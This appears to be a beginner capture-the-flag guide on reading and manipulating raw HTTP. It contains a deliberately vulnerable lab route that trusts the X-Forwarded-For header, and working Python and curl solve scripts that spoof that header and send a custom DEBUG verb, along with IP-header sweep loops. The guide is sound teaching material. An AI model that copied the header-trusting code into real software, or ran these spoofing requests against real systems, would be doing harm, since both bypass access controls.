# HTTP Request and Response Analysis

> **Category:** Web · Recon · **Difficulty:** Beginner · **Lab demo:** `solves/s06_http.py` (verified ✔)
> **Related:** [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md) · [32 Smuggling](../../challenge-types/http-request-smuggling/README.md) · [33 Cache poisoning](../../challenge-types/cache-poisoning/README.md) · Shared: HTTP basics
> **Practice first:** exercise W06 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Reading and manipulating raw HTTP (method, path, headers, body, status, response headers) to find behaviour the browser hides.
- **Objective:** Satisfy hidden server conditions such as a specific method, header, user-agent, client IP, referer or content type.
- **Concepts:** HTTP message structure; which headers the client controls (all of them); proxy headers (`X-Forwarded-For`); `Allow`/`Vary` as hints.
- **Why organisers use it:** It teaches that every part of a request is attacker-controlled, which underpins every other web bug.
- **Difficulty:** Beginner.

## Recognition
- **Descriptions:** "Only internal users", "Only our custom browser can access this", "You must come from our homepage", "Access denied for your country/IP", "Wrong method".
- **Title clues:** *headers*, *agent*, *internal*, *proxy*, *verb*, *method*, *referer*, *I'm a teapot*.
- **Signals:** 403/405/418 with a descriptive body; `Vary:` headers naming request headers; `Allow:` headers; messages mentioning IP ranges or browsers.

**Anatomy you must be able to read:**
```http
GET /http/gate HTTP/1.1          ← method, path (with query), version
Host: localhost:5000             ← which site (virtual hosting)
User-Agent: curl/8.5.0           ← client claims; trivially spoofed
X-Forwarded-For: 10.0.0.5        ← "original client IP" as reported by a proxy; spoofable if no proxy strips it
Cookie: session=...              ← state (type 07)

HTTP/1.1 403 FORBIDDEN           ← status
Vary: X-Forwarded-For            ← response depends on this request header (hint!)
Allow: GET, OPTIONS, DEBUG       ← methods accepted (from OPTIONS)
```

## Prerequisites
- **Essential**
  - Methods: GET, POST, PUT, PATCH, DELETE, OPTIONS, HEAD. **Servers may accept custom verbs.**
  - Status classes: 2xx ok, 3xx redirect (read `Location`), 4xx client problem (401 auth, 403 forbidden, 405 method, 418 teapot), 5xx server error.
  - All request headers are attacker-controlled, including `Host`, `Referer`, `User-Agent`, `Origin`, and `X-*`.
- **Helpful**
  - Spoofable IP headers: `X-Forwarded-For`, `X-Real-IP`, `X-Client-IP`, `X-Originating-IP`, `True-Client-IP`, `CF-Connecting-IP`, `Forwarded: for=`.
  - Content negotiation: `Accept`, `Content-Type` (JSON vs form vs XML change the server's parsing path).
  - `HEAD` returns headers only, which is sometimes handled by different code.
- **Advanced**
  - HTTP/1.1 framing (Content-Length vs Transfer-Encoding) → [32](../../challenge-types/http-request-smuggling/README.md).
  - Hop-by-hop headers (`Connection: X-Forwarded-For` can make a proxy strip a header).

## Tools
| Tool | Use | Command | Mistake |
|---|---|---|---|
| Burp Repeater | Edit any part, resend, compare | Ctrl+R on a request | Stale cookies |
| curl | Exact control | `curl -i -X DEBUG -H 'X-Forwarded-For: 10.0.0.5' URL` | Without `-i` you never see headers |
| `http_inspector.py` | Highlights `Vary`, `Allow`, `Server`, CORS and debug headers | `python3 http_inspector.py URL -X OPTIONS` | — |
| `response_analyzer.py` | Try many header values | `... -H "X-Forwarded-For: FUZZ" -p 1.2.3.4 -p 127.0.0.1 -p 10.0.0.1` | — |

### Scripts and automation
- **`web/http_inspector.py URL [-X METHOD] [-H 'Name: v']`**: prints the interesting headers (`Server`, `Vary`, `Allow`, CORS, `Location`, `X-*`) and missing security headers, so hints like `Vary: X-Forwarded-For` jump out.
- **`web/response_analyzer.py`** for header fuzzing:
  ```bash
  python3 response_analyzer.py http://t/gate -H "X-Forwarded-For: FUZZ" \
    -p 1.2.3.4 -p 127.0.0.1 -p 10.0.0.5 -p 192.168.1.1 -p localhost
  ```
- **IP-header sweep:**
  ```bash
  for h in X-Forwarded-For X-Real-IP X-Client-IP X-Originating-IP True-Client-IP CF-Connecting-IP; do
    echo "$h: $(curl -s -o /dev/null -w '%{http_code}' -H "$h: 127.0.0.1" http://t/admin)"; done
  ```

## Solving workflow
1. **Send the plain request with headers visible.** `curl -i URL`. Read the status, **every** response header, and the body text.
2. **Turn each hint into a hypothesis.**
   - "internal network / 10.0.0.0/8 / localhost only" → IP headers.
   - "our browser" → `User-Agent`.
   - "come from our site" → `Referer`/`Origin`.
   - 405 → other methods.
   - `Vary: X` → header X affects the response.
3. **Change one thing at a time** and compare. *Why:* if you change three headers and it works, you don't know which mattered (and the next stage may need you to know).
4. **Ask the server what it accepts:** `curl -i -X OPTIONS URL` → `Allow:`. Try every listed method, including non-standard ones.
5. **Try IP headers with matching values:** `127.0.0.1`, `localhost`, `::1`, a value inside the stated range (`10.0.0.5`), and multiple comma-separated values.
6. **Iterate:** each new response may reveal the next condition (multi-gate challenges are common).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"The debug gate only opens for our internal network."* Target: `http://localhost:5000/http/gate`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/recon.py:gate -->
_Vulnerable code: `challenges/web/scripts/lab/routes/recon.py`_

```python
@bp.route("/http/gate", methods=["GET", "POST", "OPTIONS", "DEBUG"])
def gate():
    xff = request.headers.get("X-Forwarded-For", "")
    if request.method == "OPTIONS":
        r = make_response("", 204)
        r.headers["Allow"] = "GET, OPTIONS, DEBUG"
        return r
    if not xff.startswith("10."):
        r = make_response("Access restricted to the internal network (10.0.0.0/8).\n", 403)
        r.headers["Vary"] = "X-Forwarded-For"
        return r
    if request.method == "DEBUG":
        return f"debug dump: {FLAGS['06']}\n"
    return "Internal client recognised. Nothing to show for this method.\n"
```
<!-- END lab-source routes/recon.py:gate -->

**Solve script:**
<!-- BEGIN demo-code s06 -->
_File: `challenges/web/scripts/lab/solves/s06_http.py`_

```python
"""06 HTTP request/response analysis: status, headers, methods, spoofable client headers."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/http/gate"

r = requests.get(URL)
step(f"GET -> {r.status_code}")
show("body", r.text)
show("headers", dict(r.headers))

step("'Vary: X-Forwarded-For' + message about 10.0.0.0/8 -> the app trusts XFF")
r = requests.get(URL, headers={"X-Forwarded-For": "10.0.0.5"})
step(f"GET with XFF -> {r.status_code}")
show("body", r.text)

step("OPTIONS reveals which methods the endpoint accepts")
r = requests.options(URL, headers={"X-Forwarded-For": "10.0.0.5"})
show("Allow", r.headers.get("Allow"))

step("Send the non-standard DEBUG method")
r = requests.request("DEBUG", URL, headers={"X-Forwarded-For": "10.0.0.5"})
step(f"DEBUG -> {r.status_code}")
show("body", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s06 -->

**Actual output:**
<!-- BEGIN demo-output s06 -->
```text
$ python3 solves/s06_http.py
[*] GET -> 403
    body: Access restricted to the internal network (10.0.0.0/8).
    headers: {'Server': 'Werkzeug/3.1.9 Python/3.13.18', 'Date': 'Sat, 12 Dec 2026 16:21:35 GMT', 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': '56', 'Vary': 'X-Forwarded-For', 'Connection': 'close'}
[*] 'Vary: X-Forwarded-For' + message about 10.0.0.0/8 -> the app trusts XFF
[*] GET with XFF -> 200
    body: Internal client recognised. Nothing to show for this method.
[*] OPTIONS reveals which methods the endpoint accepts
    Allow: GET, OPTIONS, DEBUG
[*] Send the non-standard DEBUG method
[*] DEBUG -> 200
    body: debug dump: FLAG{custom_verbs_and_spoofed_headers}
[+] FLAG: FLAG{custom_verbs_and_spoofed_headers}
```
<!-- END demo-output s06 -->

**Interpretation:** Two gates. (1) The 403 body names `10.0.0.0/8` and the response carries `Vary: X-Forwarded-For`, so the server makes decisions based on a header *we* send. With `X-Forwarded-For: 10.0.0.5` the gate opens but says "nothing for this method". (2) `OPTIONS` lists `DEBUG`, a non-standard verb. Sending `DEBUG` returns the flag.

**Why it works:** `X-Forwarded-For` is only trustworthy when a proxy you control overwrites it. Here the app reads it directly, so the "client IP" is whatever the client says. The custom verb was "hidden" only from browsers, which never send it.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s06 -->
_File: `challenges/web/scripts/lab/solves/s06_http.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 06 HTTP gate from a Kali terminal: read the 403 and its headers, spoof X-Forwarded-For, OPTIONS, custom verb.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/http/gate
curl -si $U | grep -E 'HTTP/|Vary|internal'
curl -si -H 'X-Forwarded-For: 10.0.0.5' $U | head -1
curl -si -X OPTIONS -H 'X-Forwarded-For: 10.0.0.5' $U | grep -i '^allow'
curl -s -X DEBUG -H 'X-Forwarded-For: 10.0.0.5' $U | tee /tmp/wk/w06; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w06 | head -1)"
```
<!-- END demo-kali s06 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s06 -->
```text
$ bash solves/s06_http.sh
HTTP/1.1 403 FORBIDDEN
Vary: X-Forwarded-For
Access restricted to the internal network (10.0.0.0/8).
HTTP/1.1 200 OK
Allow: GET, OPTIONS, DEBUG
debug dump: FLAG{custom_verbs_and_spoofed_headers}

[+] FLAG: FLAG{custom_verbs_and_spoofed_headers}
```
<!-- END demo-kali-output s06 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Not reading response headers.** Half the hints are there (`Vary`, `Allow`, `X-Hint`, `Server`).
- **Changing many things at once,** so you can't explain what worked.
- **Browser-only testing.** Browsers can't send custom verbs or arbitrary `Host`. Use curl/Repeater.
- **curl normalising things:** use `--path-as-is`; `-X HEAD` hangs (use `-I`).
- **Dead end:** you've varied method, IP headers, UA, Referer, Accept and Content-Type with no change. The gate is probably server-side state (cookie/session). Go to [07](../../challenge-types/cookie-and-session-analysis/README.md).

### Advanced techniques and variations
- **Header ordering and duplicates:** two `Host` headers, or `X-Forwarded-For: 1.1.1.1, 127.0.0.1` (some apps take the last value, some the first).
- **Absolute-URI requests:** `GET http://internal/ HTTP/1.1` with a different `Host`: proxies may route on one, apps on the other.
- **HTTP/1.0 without Host** can make servers leak internal hostnames in redirects.
- **`Range`, `If-None-Match` and cache validators** alter what is returned → [33](../../challenge-types/cache-poisoning/README.md).

## Quick reference
| | |
|---|---|
| **Recognise** | "internal only", "our browser", "wrong method", 403/405/418 with hints |
| **First 3 actions** | `curl -i URL` · `curl -i -X OPTIONS URL` · read every header (Vary/Allow/Server) |
| **Tools** | Burp Repeater, curl, http_inspector.py |
| **Key commands** | `curl -i -X DEBUG -H 'X-Forwarded-For: 10.0.0.5' -A 'CustomBrowser' -e 'http://t/' URL` |
| **Next steps** | cookie-based gate → [07](../../challenge-types/cookie-and-session-analysis/README.md) · proxy disagreement → [32](../../challenge-types/http-request-smuggling/README.md) |
| **Pitfalls** | ignoring response headers, multi-variable changes, browser-only testing |
